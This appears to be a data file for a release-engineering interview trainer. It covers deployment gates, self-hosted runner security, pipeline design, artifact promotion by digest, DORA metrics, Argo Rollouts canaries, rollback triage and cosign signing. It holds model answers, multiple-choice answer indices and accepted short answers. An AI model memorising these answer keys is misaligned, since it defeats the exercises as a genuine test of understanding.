            "I define `staging` and `production` as GitHub **environments**, and have the deploy jobs declare `environment: production`. For production I configure required reviewers, so the job pauses before it starts and, importantly, before the environment's secrets or the OIDC role for that environment are released. I also restrict deployment to protected branches or tags, optionally add a wait timer, and keep environment-specific variables and secrets scoped there rather than at repository level.\n\nThe pipeline is a chain: build once, scan, push, deploy to staging, run smoke tests, then the production job with `needs: staging` and the approval gate. The artifact is the same one by digest, so what was tested is what ships.\n\nI would be careful about two things. First, an approval gate is a control, not a review: the approver needs context, so the job summary should show the version, the changes and the staging test results. Second, prevent the author from approving their own deploy where the team size allows it, and treat the OIDC trust policy as a second line of defence by tying the production role to the production environment subject. Environment protection rules availability can depend on the plan and on repository visibility, so I would verify that in the organization's settings.",
          keyPoints: [
            'Environments with required reviewers gate secrets and OIDC role use',
            'Branch and tag restrictions on deployments',
            'Build once; promote the same digest',
            'Approver needs context in the job summary',
            'Prevent self-approval; tie cloud role to the environment',
          ],
        },
        {
          id: 'rel-environments-runners-2',
          kind: 'mcq',
          bridge: 'Good. What exactly does the approval protect?',
          interviewer:
            'A job declares environment: production, and that environment has required reviewers. What does the gate do?',
          options: [
            {
              text: 'It blocks the pull request from being merged until a reviewer approves',
              why: 'That is branch protection, a separate feature. Environment reviewers act on deployment jobs, not on merging.',
            },
            {
              text: 'It pauses the job until approval, before the job can use the environment’s secrets',
              why: 'The job waits in a pending state, and secrets and environment-scoped credentials are only released after an approver allows it.',
            },
            {
              text: 'It reviews the code diff automatically',
              why: 'No analysis of the code is done; it is a human approval step on the deployment.',
            },
            {
              text: 'It applies to every job in the repository',
              why: 'Only jobs that reference that environment are gated.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'rel-environments-runners-3',
          kind: 'oneword',
          bridge: 'Now the runners. Someone proposes self-hosted runners to save money and reach private networks.',
          interviewer:
            'What word describes self-hosted runners that take one job and are then destroyed, which limits cross-job contamination and persistence by an attacker?',
          accepted: ['ephemeral', 'ephemeral runners', 'just-in-time', 'jit', 'jit runners', 'single-use', 'one-shot'],
          explanation:
            'Ephemeral runners register, run a single job, and are torn down, so a malicious job cannot leave a backdoor, steal the next job’s secrets from disk, or poison a shared workspace. Autoscaling controllers that create a fresh runner per job are the usual way to run them.',
        },
        {
          id: 'rel-environments-runners-4',
          kind: 'open',
          bridge: 'Yes. Walk me through the risks in more detail.',
          interviewer:
            'What are the security risks of self-hosted runners, and what would you require before approving them?',
          modelAnswer:
            "A self-hosted runner executes whatever the workflow says, on a machine inside my network. The biggest risk is running untrusted code on it: a pull request from a fork on a **public** repository can run arbitrary commands on my hardware, with access to the internal network, cloud metadata endpoints and anything cached on disk. So I do not attach self-hosted runners to public repositories, and I restrict them to specific private repositories through runner groups.\n\nSecond, persistence. A long-lived runner keeps its filesystem, Docker cache and credentials between jobs, so one malicious or buggy job can plant something that affects the next one, possibly from a different team. I would require **ephemeral** runners, created per job in a fresh VM or container, using autoscaling.\n\nThird, network blast radius. The runner should sit in an isolated subnet with egress controls and no standing credentials: it should use OIDC for cloud access, not instance profiles with broad rights, and metadata access should be restricted. I would also patch and rebuild the runner image regularly, log what ran where, and separate runners for trusted and untrusted workflows. The cost saving has to be weighed against that operational and security burden; hosted runners are often the better trade.",
          keyPoints: [
            'Untrusted code from forks must not run on internal hardware',
            'Restrict with runner groups to private repositories',
            'Ephemeral runners prevent persistence between jobs',
            'Network isolation, no broad instance credentials, OIDC',
            'Weighs the cost saving against operational burden',
          ],
        },
      ],
      takeaway:
        'Environments gate secrets and promotion; self-hosted runners put untrusted code next to your network, so keep them private, ephemeral and isolated.',
    },

    // ───────────────────────── I. Pipeline design ─────────────────────────
    {
      id: 'rel-pipeline-design',
      title: 'Pipeline design, flaky tests and trunk-based development',
      level: 'warmup',
      setup:
        'Developers complain that CI takes 45 minutes and fails randomly. The interviewer asks you to redesign it.',
      steps: [
        {
          id: 'rel-pipeline-design-1',
          kind: 'open',
          interviewer:
            'Our pipeline runs everything sequentially in 45 minutes. How would you redesign it for fast feedback?',
          modelAnswer:
            "I would organize it by how fast and how cheap each check is, and fail as early as possible. First come the seconds-long checks: formatting, lint, type checking, and secret scanning. Next, fast unit tests, which sit at the wide base of the **test pyramid**. Slower integration tests and a small number of end-to-end tests run after that, in parallel, since they sit at the narrow top and are the most expensive and the flakiest.\n\nThen I fix the structure. Independent stages run in parallel, and big test suites are sharded across runners. I cache dependencies and build layers, and only run what a change affects where the tooling allows it, for example path filters or affected-project detection in a monorepo. The build should happen once and the artifact be reused downstream.\n\nI would set targets: lint and unit feedback in under about ten minutes, which is a common rule of thumb, and I would watch the p50 and p95 of pipeline duration, queue time on runners, and the failure rate that is not caused by a real bug. Speed is a feature: if CI is slow, developers batch changes up, which makes each change bigger and riskier.",
          keyPoints: [
            'Cheapest and fastest checks first; fail early',
            'Test pyramid: many unit, fewer integration, few end-to-end',
            'Parallelize and shard; cache dependencies',
            'Build once, reuse the artifact',
            'Measures duration percentiles and non-bug failures',
          ],
        },
        {
          id: 'rel-pipeline-design-2',
          kind: 'mcq',
          bridge: 'Good. Now the flaky end-to-end tests that you mentioned.',
          interviewer:
            'A test fails about one run in ten with no code change. What is the best long-term way to handle flaky tests?',
          options: [
            {
              text: 'Automatically retry every failed test three times and move on',
              why: 'Blind retries hide the signal, slow the pipeline, and let genuinely racy bugs reach production. A bounded retry can be a stopgap, but it is not management.',
            },
            {
              text: 'Detect them from history, quarantine them out of the blocking path, track them with an owner and a deadline, and fix the root cause',
              why: 'This keeps the main branch trustworthy while the flake is still visible and owned. Quarantine without a deadline just becomes a graveyard, so tracking matters.',
            },
            {
              text: 'Delete every end-to-end test',
              why: 'You lose the coverage that only end-to-end tests give. The right move is a small, stable end-to-end layer, not none.',
            },
            {
              text: 'Ask developers to re-run the pipeline manually until it passes',
              why: 'This trains everyone to ignore red builds, which is how real failures get merged.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'rel-pipeline-design-3',
          kind: 'oneword',
          bridge: 'Agreed. Now the branching model that keeps pipelines short in the first place.',
          interviewer:
            'Which development model has everyone integrating into one main branch at least daily, with only very short-lived branches?',
          accepted: ['trunk-based', 'trunk based', 'trunk-based development', 'trunk', 'tbd'],
          explanation:
            'Trunk-based development keeps changes small and integration continuous. It relies on feature flags to merge unfinished work safely and on a fast, trusted pipeline, and it avoids the merge pain and big-bang releases of long-lived branches.',
        },
        {
          id: 'rel-pipeline-design-4',
          kind: 'open',
          bridge: 'Some teams push back on that. Make your case.',
          interviewer:
            'A team lead argues for long-lived release branches because they feel safer. How do you respond, and when are they right?',
          modelAnswer:
            "I would take the concern seriously, because the instinct is about risk, and then show where the risk actually lives. Long-lived branches defer integration: changes pile up, merges get painful, and the eventual big merge is the riskiest event in the cycle. Small, frequent changes into trunk are easier to review, test and revert, and they are exactly what DORA research associates with better delivery performance.\n\nThe safety the lead wants comes from other mechanisms: a fast and trusted pipeline, feature flags so unfinished work is dark, branch protection with required checks, and progressive delivery with automated rollback. I would pilot it on one service and measure lead time and change failure rate before and after, so the conversation is about data.\n\nThey are right in specific cases. If you must support several released versions at once, as with a shipped library, an on-prem product or a mobile app with slow rollouts, you need **short-lived release branches** for backports and hotfixes cut from trunk, not a permanent divergent line of development. Regulated environments may also need a separate stabilization window. My position is trunk-based as the default, with release branches as a deliberate exception.",
          keyPoints: [
            'Long-lived branches defer integration and create big risky merges',
            'Safety comes from fast CI, flags, protection and progressive delivery',
            'Proposes a measured pilot',
            'Release branches are valid for supported multi-version products',
            'Cuts them from trunk for backports, not for ongoing development',
          ],
        },
      ],
      takeaway:
        'Order checks by cost, parallelize, quarantine flakes with ownership, and integrate to trunk daily behind flags; keep release branches only where several versions must be supported.',
    },

    // ───────────────────────── J. Versioning and artifacts ─────────────────────────
    {
      id: 'rel-versioning-artifacts',
      title: 'Semver, changelogs and immutable artifacts',
      level: 'core',
      setup:
        'The interviewer asks how versions and artifacts flow from a commit all the way to production.',
      steps: [
        {
          id: 'rel-versioning-artifacts-1',
          kind: 'open',
          interviewer:
            'Describe how you would version releases, generate changelogs automatically, and make sure the thing we deploy to production is exactly what we tested.',
          modelAnswer:
            "For versions I use **semantic versioning**: major for breaking changes, minor for backwards-compatible features, patch for fixes. That is most important for libraries and public APIs, where consumers rely on the contract. For internal services, the more useful identifier is often the commit SHA, with a semver tag as a human label.\n\nTo automate the changelog, I use **conventional commits**, with prefixes like `feat:`, `fix:` and a breaking-change marker, enforced by a commit or PR-title lint. A release tool such as release-please or semantic-release reads the history, decides the next version, writes the changelog and cuts the tag, so releases are a by-product of merging rather than a manual ritual.\n\nThe key principle is **build once, promote the same artifact**. CI builds the image a single time, tags it with the commit SHA, pushes it to the registry, and records the **digest**. Staging and production deploy that exact digest, never rebuilding. Rebuilding for production means you ship something that was never tested, since base images, dependency resolution and timestamps can differ. I also make tags in the registry immutable where supported, and add provenance and an SBOM to the artifact. Configuration differs per environment but the binary does not.",
          keyPoints: [
            'Semver communicates breaking, feature and fix changes',
            'Conventional commits drive automated version and changelog',
            'Build once, promote the same digest',
            'Never rebuild per environment',
            'Immutable tags, provenance and SBOM attached',
          ],
        },
        {
          id: 'rel-versioning-artifacts-2',
          kind: 'mcq',
          bridge: 'Good. Quick check on the version bump itself.',
          interviewer:
            'You remove a field from a public API response that clients may depend on. Under semantic versioning, which bump is this?',
          options: [
            {
              text: 'Patch',
              why: 'Patch is for backwards-compatible bug fixes. Removing a field breaks existing consumers.',
            },
            {
              text: 'Minor',
              why: 'Minor is for backwards-compatible additions. Removal is not compatible.',
            },
            {
              text: 'Major',
              why: 'A change that can break existing consumers requires a major bump, which is the signal that they must review before upgrading.',
            },
            {
              text: 'No bump is needed for API changes',
              why: 'Any change to the public contract needs a version signal, otherwise consumers get surprised.',
            },
          ],
          answerIndex: 2,
        },
        {
          id: 'rel-versioning-artifacts-3',
          kind: 'oneword',
          bridge: 'Right. What is the identifier you should deploy by, so a tag cannot move under you?',
          interviewer:
            'Container tags can be repointed. What is the content-addressed identifier that you should deploy by instead?',
          accepted: ['digest', 'image digest', 'sha256', 'sha256 digest', 'content digest'],
          explanation:
            'An image digest is a hash of the image manifest, so it names exactly one set of bytes. Referencing image@sha256:... guarantees that what runs is what was built, tested and scanned, even if someone later pushes a different image to the same tag.',
        },
        {
          id: 'rel-versioning-artifacts-4',
          kind: 'code-bug',
          bridge: 'Here is a pipeline that claims to promote artifacts.',
          interviewer: 'Staging passed but production broke on something staging never saw. Click the line that breaks the promise.',
          code: {
            lang: 'yaml',
            source: `jobs:
  build:
    runs-on: ubuntu-latest
    outputs:
      digest: \${{ steps.push.outputs.digest }}
    steps:
      - id: push
        run: ./build-and-push.sh
  staging:
    needs: build
    runs-on: ubuntu-latest
    steps:
      - run: ./deploy.sh staging app@\${{ needs.build.outputs.digest }}
  production:
    needs: staging
    runs-on: ubuntu-latest
    environment: production
    steps:
      - run: ./build-and-push.sh && ./deploy.sh production app:latest`,
          },
          bugLines: [19],
          explanation:
            'Production rebuilds the image and deploys a mutable tag, so what runs is not the artifact that passed staging. Base image updates, dependency resolution or a moved latest tag can change the result. Deploy the digest produced once by the build job.',
          fixedSource: `      - run: ./deploy.sh production app@\${{ needs.build.outputs.digest }}`,
        },
      ],
      takeaway:
        'Use semver and conventional commits to automate versions and changelogs, and promote one immutable, digest-addressed artifact through every environment.',
    },

    // ───────────────────────── K. DORA ─────────────────────────
    {
      id: 'rel-dora',
      title: 'DORA metrics and how to move them',
      level: 'warmup',
      setup:
        'An engineering director wants a scorecard for delivery performance and asks you what to measure and what to do about it.',
      steps: [
        {
          id: 'rel-dora-1',
          kind: 'open',
          interviewer:
            'What are the DORA metrics, what does each tell you, and how would you improve them?',
          modelAnswer:
            "There are four core ones, in two groups. **Deployment frequency** and **lead time for changes**, from commit to running in production, measure throughput. **Change failure rate**, the share of deployments that cause a failure needing remediation, and **time to restore service** measure stability. The more recent DORA reports renamed the last one failed deployment recovery time and added deployment rework rate, with reliability tracked as a separate dimension, so I would check which version of the model a scorecard follows and not treat the four as the whole picture.\n\nThe main finding is that speed and stability are not a trade-off: good teams are strong on both, because they ship small changes often.\n\nTo improve them, I attack batch size first. Smaller changes, trunk-based development and flags raise frequency and cut lead time. A fast, reliable pipeline and automated testing cut lead time and failure rate. Progressive delivery with automatic rollback reduces blast radius and time to restore, and good observability with runbooks cuts detection and diagnosis time.\n\nI would measure these from systems of record, such as the deploy tool and the incident tracker, not from surveys. And I would warn against using them to rank individuals or teams: once a metric is a target, people game it, for instance by splitting deploys or by not declaring incidents. They are for finding bottlenecks in the system.",
          keyPoints: [
            'Four metrics: deploy frequency, lead time, change failure rate, time to restore',
            'Throughput versus stability, and they correlate',
            'Smaller batches and trunk-based work move several at once',
            'Progressive delivery and observability cut restore time',
            'Measure from systems and do not weaponize the metrics',
          ],
        },
        {
          id: 'rel-dora-2',
          kind: 'mcq',
          bridge: 'Good. Now an intervention and which metric it hits.',
          interviewer:
            'A team is told to reduce change failure rate. Which move is most likely to help both change failure rate and lead time?',
          options: [
            {
              text: 'Add a manual approval board for every release',
              why: 'Heavy approvals lengthen lead time and, according to the research, do not reliably reduce failures. They tend to increase batch size.',
            },
            {
              text: 'Release once a month instead of weekly so there is more time to test',
              why: 'Bigger, rarer releases carry more changes each and are harder to diagnose and roll back, which usually raises the failure rate.',
            },
            {
              text: 'Make changes smaller, with automated tests and progressive rollout',
              why: 'Small changes are easier to review, test and revert, and automation shortens the path to production. It improves both measures together.',
            },
            {
              text: 'Freeze deploys on Fridays only',
              why: 'This moves risk around the calendar without lowering it, and it does not help lead time.',
            },
          ],
          answerIndex: 2,
        },
        {
          id: 'rel-dora-3',
          kind: 'oneword',
          bridge: 'Yes. Let me check the terminology on the stability side.',
          interviewer:
            'Which DORA metric is the percentage of deployments that lead to a degraded service and need a rollback, hotfix or patch?',
          accepted: ['change failure rate', 'cfr', 'change fail rate', 'failure rate'],
          explanation:
            'Change failure rate is failed deployments divided by total deployments. It depends on a consistent definition of failure, so teams should agree what counts, such as a rollback or hotfix within some period, and capture it automatically.',
        },
        {
          id: 'rel-dora-4',
          kind: 'open',
          bridge: 'Fair. Now suppose your lead time is long, but nobody knows where the time goes.',
          interviewer:
            'Lead time for changes is 12 days. How do you find out why, and what do you change first?',
          modelAnswer:
            "I would not start by guessing; I would break the 12 days into stages with timestamps from the tools: first commit to pull request opened, wait for first review, review to approval, approval to merge, merge to deploy in staging, and staging to production. A value-stream view like this almost always shows that most of the time is **waiting**, not working: review queues, flaky retries, manual approvals, or a weekly release train.\n\nThen I attack the largest queue. If review wait dominates, I look at pull request size and set a review-latency expectation, since smaller changes get reviewed faster. If the pipeline is slow or flaky, I apply the fast-feedback and quarantine practices. If merge to production is the gap, I look at the release process itself: replace a weekly train with continuous deployment behind flags and automated checks.\n\nI would change one bottleneck at a time and watch the median and the 85th or 95th percentile of lead time, as outliers hide in the average. I would also watch change failure rate alongside, to be sure I am not buying speed with instability. The outcome I want is a trend, for example days down to hours, not a vanity number.",
          keyPoints: [
            'Break lead time into timestamped stages',
            'Most time is usually waiting in queues',
            'Fix the largest bottleneck first: review, pipeline or release train',
            'Track percentiles, not just the mean',
            'Watch change failure rate to avoid trading stability for speed',
          ],
        },
      ],
      takeaway:
        'DORA metrics describe system health; small batches, fast pipelines and progressive delivery move throughput and stability together, and the data should find bottlenecks rather than rank people.',
    },

    // ───────────────────────── L. Canary with Argo Rollouts ─────────────────────────
    {
      id: 'rel-canary-analysis',
      title: 'Automated canary with Argo Rollouts',
      level: 'deep',
      setup:
        'You are building the production stage of a pipeline, and the interviewer wants it to abort itself when the error rate breaches the SLO.',
      steps: [
        {
          id: 'rel-canary-analysis-1',
          kind: 'open',
          interviewer:
            'Design a canary stage that promotes automatically when healthy and aborts on its own when the error rate breaches the SLO. What are the moving parts?',
          modelAnswer:
            "I would use Argo Rollouts, which replaces a Deployment with a `Rollout` resource that has a canary strategy: a list of steps like set the weight to 10%, run analysis, pause, go to 50%, and so on. Traffic can be split by replica counts alone, which is only approximate, or precisely through an ingress controller or service mesh integration, which I would prefer for small percentages.\n\nThe automatic decision comes from an **AnalysisTemplate**, which queries a metrics provider such as Prometheus on an interval and compares the result with a success condition, for example 5xx ratio below 1% for the canary. A failure limit sets how many bad measurements are tolerated. If the analysis fails, the rollout is **aborted** and traffic returns to the stable version, with no human involved.\n\nTwo practical points. I compare the canary against a meaningful threshold derived from the SLO, and I make sure the query only measures canary traffic, otherwise stable traffic dilutes the signal. Also, the analysis needs enough traffic to be meaningful, so low-traffic services need longer steps or synthetic load. I would test the abort path deliberately by shipping a version that returns errors, and watch that rollback happens within the expected time.",
          keyPoints: [
            'Rollout resource with weighted steps',
            'Precise traffic split needs ingress or mesh integration',
            'AnalysisTemplate queries metrics against a success condition',
            'Failure aborts and restores the stable version automatically',
            'Query isolates canary traffic; test the abort path',
          ],
          code: {
            lang: 'yaml',
            caption: 'AnalysisTemplate checking the canary error ratio. The Rollout analysis step passes canary-hash, for example from podTemplateHashValue: Latest.',
            source: `apiVersion: argoproj.io/v1alpha1
kind: AnalysisTemplate
metadata:
  name: error-rate
spec:
  args:
    - name: canary-hash
  metrics:
    - name: error-ratio
      interval: 1m
      failureLimit: 2
      successCondition: result[0] < 0.01
      provider:
        prometheus:
          address: http://prometheus.monitoring:9090
          query: |
            sum(rate(http_requests_total{app="api",status=~"5..",rollouts_pod_template_hash="{{args.canary-hash}}"}[2m]))
            /
            sum(rate(http_requests_total{app="api",rollouts_pod_template_hash="{{args.canary-hash}}"}[2m]))`,
          },
        },
        {
          id: 'rel-canary-analysis-2',
          kind: 'code-fill',
          bridge: 'That is the judge. Now wire it into the rollout.',
          interviewer: 'Fill in the blanks to define the resource kind and an analysis step in the canary.',
          lang: 'yaml',
          template: `apiVersion: argoproj.io/v1alpha1
kind: ___
metadata:
  name: api
spec:
  strategy:
    canary:
      steps:
        - setWeight: 10
        - ___:
            templates:
              - templateName: error-rate
        - setWeight: 50
        - pause: {duration: 5m}`,
          blanks: [['Rollout'], ['analysis']],
          explanation:
            'A Rollout is the Argo Rollouts replacement for a Deployment, and the canary strategy lists steps. In recent versions an analysis step runs the named AnalysisTemplate inline, and the rollout only continues if it succeeds. Background analysis that runs across all steps is also supported, and the exact field names are worth checking against the version you run.',
        },
        {
          id: 'rel-canary-analysis-3',
          kind: 'mcq',
          bridge: 'Good. Now the failure case.',
          interviewer:
            'During the 10% step, the analysis breaches its failure limit. What does Argo Rollouts do?',
          options: [
            {
              text: 'It continues to 50% but sends an alert',
              why: 'A failed analysis stops progression. Continuing would defeat the point of automated gating.',
            },
            {
              text: 'It aborts the rollout and shifts traffic back to the stable version',
              why: 'The rollout is marked degraded or aborted and the canary is scaled down, with traffic returning to stable, with no manual action required.',
            },
            {
              text: 'It waits indefinitely for a human to click promote',
              why: 'Manual promotion is for pause steps. A failed analysis is an automatic abort.',
            },
            {
              text: 'It deletes the Rollout resource',
              why: 'The resource stays so you can inspect it and fix forward. Abort changes state, it does not delete the object.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'rel-canary-analysis-4',
          kind: 'open',
          bridge: 'Good. Last, the interplay with GitOps.',
          interviewer:
            'The cluster is managed by Argo CD from Git. What goes wrong when a rollout aborts, and how do you handle it so Git and the cluster agree?',
          modelAnswer:
            "The abort leaves a mismatch on purpose. Git still declares the new image, but the Rollout has refused it and keeps running stable. Two things can go wrong. A GitOps controller may report the application as degraded or out of sync and try to push it again, and the team may see green in Git while production is on the old version, which is confusing.\n\nI handle it in a few steps. First, the aborted state is a signal, so the pipeline should surface it: notifications to the team channel and a failing deployment status on the commit, not a silent rollback. Second, the fix is a **Git revert or a fix-forward commit**, not a manual kubectl change, so that the declared state in Git matches the desired state again. Third, I configure the sync behaviour deliberately: aborted rollouts should not be retried in a loop, and I check how my Argo CD version treats the Rollout health status, since health assessment for custom resources is supported but worth verifying.\n\nI would also keep the previous stable ReplicaSet around long enough for quick rollback, and record the failed analysis result as evidence, so the postmortem can ask whether the SLO threshold was right.",
          keyPoints: [
            'Abort leaves Git ahead of the cluster by design',
            'Surface the abort loudly, not silently',
            'Fix through Git revert or fix-forward, not manual cluster edits',
            'Avoid retry loops; verify health reporting for Rollouts',
            'Keep the analysis result as postmortem evidence',
          ],
        },
      ],
      takeaway:
        'An AnalysisTemplate turns the SLO into an automated judge: promote on healthy metrics, abort and return to stable on failure, and reconcile Git through a revert or a fix-forward commit.',
    },

    // ───────────────────────── M. Rollback triage ─────────────────────────
    {
      id: 'rel-rollback-triage',
      title: 'Ten minutes after a deploy: roll back or roll forward',
      level: 'core',
      setup:
        "The pager goes off ten minutes after a release and error rates are climbing. The interviewer wants your first five moves.",
      steps: [
        {
          id: 'rel-rollback-triage-1',
          kind: 'open',
          interviewer:
            "Checkout 5xx jumped right after a deploy went out. You are the incident commander. What do you do in the first ten minutes, and how do you decide between rolling back and rolling forward?",
          modelAnswer:
            "Mitigate first, diagnose second. The cheapest question is: did anything ship near the start of the problem? I check the deploy markers on the error graph and the change feed, including feature flag flips and config changes, not just code. If one lines up, that change is my prime suspect.\n\nThen I pick the fastest safe mitigation, in this order: turn off a flag if the change was behind one, roll back the deploy, and only then think about fixing forward. Rollback is my default because it's a known-good state and takes minutes, whereas a fix-forward needs a diagnosis, a review and a full pipeline run while users are failing.\n\nI roll forward only when rolling back is unsafe: the release included a destructive migration or a data format change that the old version can't read, or the previous version has its own known bug. That's why compatibility with the previous version is a release gate, not a nicety.\n\nWhile one person does the mitigation, someone else posts status and keeps a timeline. After the rollback I confirm recovery on the SLI, not on the deploy tool saying done, keep the bad build quarantined, and only then start root cause. For Kubernetes the rollback is `rollout undo`, for Helm `helm rollback`, and with Argo CD I revert in Git, since an auto-synced app would just reapply the bad commit.",
          keyPoints: [
            'Mitigate before diagnosing; correlate with deploys, flags and config changes',
            'Order of mitigations: flag off, rollback, then fix forward',
            'Roll forward only when rollback is unsafe, such as destructive migrations',
            'Verify recovery on the SLI, with separate roles for fixing and communicating',
            'In GitOps, rollback means a Git revert',
          ],
          code: {
            lang: 'bash',
            source:
              'kubectl rollout history deployment/api\nkubectl rollout undo deployment/api\nkubectl rollout status deployment/api --timeout=5m\nhelm rollback payments 14 --wait',
          },
        },
        {
          id: 'rel-rollback-triage-2',
          kind: 'code-fill',
          bridge: "Good. Show me the Kubernetes command you reach for.",
          interviewer: 'Fill in the subcommand that reverts a Deployment to its previous ReplicaSet.',
          lang: 'bash',
          template: 'kubectl rollout ___ deployment/api',
          blanks: [['undo']],
          explanation:
            'rollout undo reverts to the previous revision, or to a specific one with --to-revision. It relies on retained ReplicaSet history, so revisionHistoryLimit must not be zero, and under GitOps the cluster will drift from Git until you also revert the commit.',
        },
        {
          id: 'rel-rollback-triage-3',
          kind: 'mcq',
          bridge: "Right. Now the GitOps wrinkle.",
          interviewer:
            'The app is managed by Argo CD with automated sync and self-heal on. You run the Kubernetes undo on the Deployment. What happens, and what is the correct rollback?',
          options: [
            {
              text: 'The undo sticks, because Argo CD only reacts to Git changes',
              why: 'Self-heal reverts out-of-band changes to live state, so the bad revision comes back within minutes.',
            },
            {
              text: 'Argo CD reverts the undo to match Git, so the correct rollback is a Git revert of the bad commit, or pausing auto-sync first as a break-glass step',
              why: 'Correct. Git is the desired state. Revert the commit and let Argo sync it, or pause automation explicitly if you need a faster manual path, and follow up in Git.',
            },
            {
              text: 'The Deployment is deleted and recreated from Git',
              why: 'Argo reapplies the manifest, it does not delete and recreate on drift.',
            },
            {
              text: 'Argo CD ignores changes to Deployments by default',
              why: 'It does not ignore them. Differences are flagged, and self-heal reverts them unless you configure ignoreDifferences.',
            },
          ],
          answerIndex: 1,
        },
      ],
      takeaway:
        'Mitigate first: flag off, then rollback, roll forward only when the old version cannot run. Under GitOps the rollback is a Git revert.',
    },

    // ───────────────────────── N. Signing and provenance ─────────────────────────
    {
      id: 'rel-signing-provenance',
      title: 'Signing images and verifying provenance before deploy',
      level: 'deep',
      setup:
        "The interviewer asks how you would prove, at deploy time, that the image in production came from your pipeline and nobody swapped it.",
      steps: [
        {
          id: 'rel-signing-provenance-1',
          kind: 'open',
          interviewer:
            "How do you prove the image running in prod was built by our CI from our repo, and not pushed by someone with registry access? Cover signing, provenance and where verification happens.",
          modelAnswer:
            "Digests tell me an image is unchanged, but not who built it. So I add a signature and an attestation to the digest.\n\nIn CI, after pushing, I sign the image **by digest** with cosign using keyless signing: the job's OIDC token gets exchanged for a short-lived certificate tied to the workflow identity, and the signature lands in a transparency log. No long-lived signing key sits in a secret. I also attach an SBOM and a build provenance attestation, for example in the SLSA provenance format, which records the repo, commit and workflow that built it.\n\nSigning alone proves nothing until something checks it, so verification must be enforced where it matters: an admission policy in the cluster, such as Kyverno or Sigstore's policy controller, that rejects images without a valid signature from the expected identity. The key detail is the policy pins the **certificate identity and issuer**, meaning this repo's release workflow, not just any valid Sigstore signature, because anyone can get a valid signature for their own identity.\n\nThe limits: it proves origin and integrity, not that the code is safe, so I still scan for vulnerabilities. It also needs a break-glass path and a rollout in audit mode first, since enforcing on day one will block legitimate system images.",
          keyPoints: [
            'Digest gives integrity; signature and provenance give origin',
            'Keyless cosign signing with the job OIDC identity, by digest',
            'SBOM and provenance attestations attached',
            'Admission policy verifies signature and pins certificate identity and issuer',
            'Roll out in audit mode first; signing does not mean the code is safe',
          ],
          code: {
            lang: 'bash',
            source:
              'cosign sign --yes ghcr.io/acme/api@sha256:<digest>\ncosign verify ghcr.io/acme/api@sha256:<digest> \\\n  --certificate-identity-regexp "^https://github.com/acme/api/.github/workflows/release.yml@" \\\n  --certificate-oidc-issuer https://token.actions.githubusercontent.com',
          },
        },
        {
          id: 'rel-signing-provenance-2',
          kind: 'code-bug',
          bridge: "Good. Here is a release job that signs the image. A reviewer says the signature can end up on the wrong bits.",
          interviewer: 'Click the line that makes the signature unreliable.',
          code: {
            lang: 'yaml',
            source:
              "permissions:\n  contents: read\n  id-token: write\n  packages: write\nsteps:\n  - id: push\n    run: ./build-and-push.sh\n  - run: cosign sign --yes ghcr.io/acme/api:latest",
          },
          bugLines: [8],
          explanation:
            'Signing a tag signs whatever the tag points to when the command resolves it, and tags can move between build and sign. Sign the digest returned by the push step, such as ghcr.io/acme/api@ followed by the digest output of the push step.',
          fixedSource:
            "  - run: cosign sign --yes ghcr.io/acme/api@\${{ steps.push.outputs.digest }}",
        },
        {
          id: 'rel-signing-provenance-3',
          kind: 'mcq',
          bridge: "Right. Now the policy side, where teams get it wrong.",
          interviewer:
            'Your admission policy accepts any image with a valid Sigstore signature. Why is that not enough?',
          options: [
            {
              text: 'Valid signatures expire after an hour, so deploys will fail',
              why: 'The short-lived certificate matters at signing time, and verification uses the transparency log record. Expiry is not the core problem.',
            },
            {
              text: 'Anyone can obtain a valid keyless signature for their own identity, so the policy must pin the expected workflow identity and OIDC issuer',
              why: 'Correct. A signature proves who signed, so you have to say which identity you trust, otherwise an attacker signs a malicious image with their own account.',
            },
            {
              text: 'Signatures only work for images under 100 MB',
              why: 'Signatures attach to the digest and do not depend on image size.',
            },
            {
              text: 'Sigstore signatures cannot be verified inside a cluster',
              why: 'Admission controllers such as Kyverno and the Sigstore policy controller verify them in-cluster.',
            },
          ],
          answerIndex: 1,
        },
      ],
      takeaway:
        'Sign the digest, attach provenance, and enforce verification at admission with a pinned workflow identity. Roll out in audit mode first.',
    },
  ],
}
